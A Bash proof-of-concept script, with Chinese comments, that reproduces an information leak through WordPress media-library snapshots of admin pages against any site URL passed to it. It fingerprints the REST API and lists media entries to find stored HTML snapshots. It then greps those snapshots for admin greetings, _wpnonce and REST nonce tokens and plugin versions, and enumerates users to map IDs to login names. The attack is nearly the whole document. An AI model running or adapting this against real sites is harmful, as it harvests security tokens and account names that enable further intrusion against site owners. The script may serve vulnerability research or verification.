#!/usr/bin/env bash
# WordPress 媒体库后台页面快照信息泄露 —— 通用复现脚本
# 用法: ./wp_media_snapshot_leak.sh https://blog.example.com
# 铁律: 本机有系统代理必须 --noproxy '*'；串行只读 GET，别放大。

H="${1:?usage: $0 https://<wp-host>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --noproxy '*' -A "$UA")

echo "== [0] 指纹 =="
"${C[@]}" -o /dev/null -w 'wp-json/ -> %{http_code} %{size_download}\n' "$H/wp-json/"
"${C[@]}" "$H/wp-json" | head -c 200; echo

echo "== [1] 枚举媒体，筛 text/html 附件 =="
"${C[@]}" -o media.json "$H/wp-json/wp/v2/media?per_page=100&_fields=id,date,post,author,title,mime_type,source_url"
python3 - <<'PY'
import json
try:
    d = json.load(open('media.json'))
except Exception as e:
    print('[!] media.json 不可解析（可能 401/被 CDN 重写）:', e); raise SystemExit
if isinstance(d, dict):
    print('[!] 返回对象而非数组:', list(d)[:5]); raise SystemExit
print(f'[*] 本页 {len(d)} 条附件')
for m in d:
    if m.get('mime_type') == 'text/html':
        print('[HIT]', m.get('id'), m.get('date'), 'author=%s' % m.get('author'),
              'post=%s' % m.get('post'), m.get('source_url'))
PY

echo "== [2] 逐个下载命中项并抓关键串（手动填上一步的 source_url） =="
echo '  curl -sS -k --noproxy "*" -A "$UA" -o snap.html "<source_url>"'
echo '  grep -oE "Howdy, [^<]{1,40}|_wpnonce=[0-9a-f]{10}|createNonceMiddleware\\( *\\"[0-9a-f]{10}\\"|plugins/[a-z0-9-]+/[^\\"]*\\?ver=[0-9.]+" snap.html'

echo "== [3] 作者 id -> 登录名（交叉确认快照归属） =="
"${C[@]}" "$H/wp-json/wp/v2/users?per_page=100&_fields=id,slug,name" | head -c 1500; echo

# 反面校准（应 401）：确认站点未整体放开用户编辑数据
echo "== [4] 反面校准 =="
"${C[@]}" -o /dev/null -w 'users?context=edit -> %{http_code}\n' "$H/wp-json/wp/v2/users?context=edit"